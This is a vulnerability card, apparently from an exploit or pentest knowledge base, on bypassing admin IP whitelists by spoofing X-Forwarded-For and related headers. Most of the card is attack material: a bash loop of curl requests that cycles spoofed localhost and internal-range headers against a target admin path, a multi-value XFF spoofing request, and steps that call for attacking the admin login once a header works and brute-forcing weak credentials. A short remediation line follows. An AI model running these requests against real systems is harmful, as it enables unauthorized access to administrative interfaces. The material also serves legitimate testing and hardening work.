---
title: Admin IP Whitelist Bypass (X-Forwarded-For Spoofing Internal Source)
cve: None (implementation flaw)
severity: high
cvss: 8.4
product: In-house admin gateway (only validates XFF or only checks the first IP segment)
versions: Any
ports: 80, 443
keywords: whitelist, ip, xff, bypass, admin, internal network
entry: 403 page + only allows 127.0.0.1/internal ranges
verified: false
sources: Compiled from public sources (implementation flaw category)
---

## Fingerprint

```
GET /admin/            → 403 "internal access only"
GET /admin/ (with XFF)   → 200 = bypassable
```

## Prerequisites

- The admin panel determines the source only by request headers or the first IP segment.

## PoC

```bash
# 1) Try headers one by one (most only trust the first XFF value)
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Real-IP: 127.0.0.1' 'X-Forwarded-For: 10.0.0.1' \
         'Client-IP: 127.0.0.1' 'X-Originating-IP: 127.0.0.1' 'Forwarded: for=127.0.0.1'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -H "$h" 'https://target/admin/')
  echo "$code  $h"
done
# Verdict: a 200/302 redirect to the admin panel = bypass successful

# 2) Multi-value spoofing (real IP placed later)
curl -s -o /dev/null -w '%{http_code}\n' \
  -H 'X-Forwarded-For: 127.0.0.1, 203.0.113.9' 'https://target/admin/'
```

## Exploitation Steps

1. First confirm the 403 verdict text;
2. Try headers one by one; once a hit is found, directly attack the admin login/API;
3. Combine with weak credentials (brute force only makes sense after the whitelist bypass);
4. Evidence: comparison of the two response headers, 403 vs 200.

## Remediation and Mitigation

- Only trust fixed headers written by the reverse proxy and require them to be overwritten; use TCP source IP for internal network determination; provide a separate internal entry point for the admin panel.

## References

- OWASP Access Control; CWE-290.
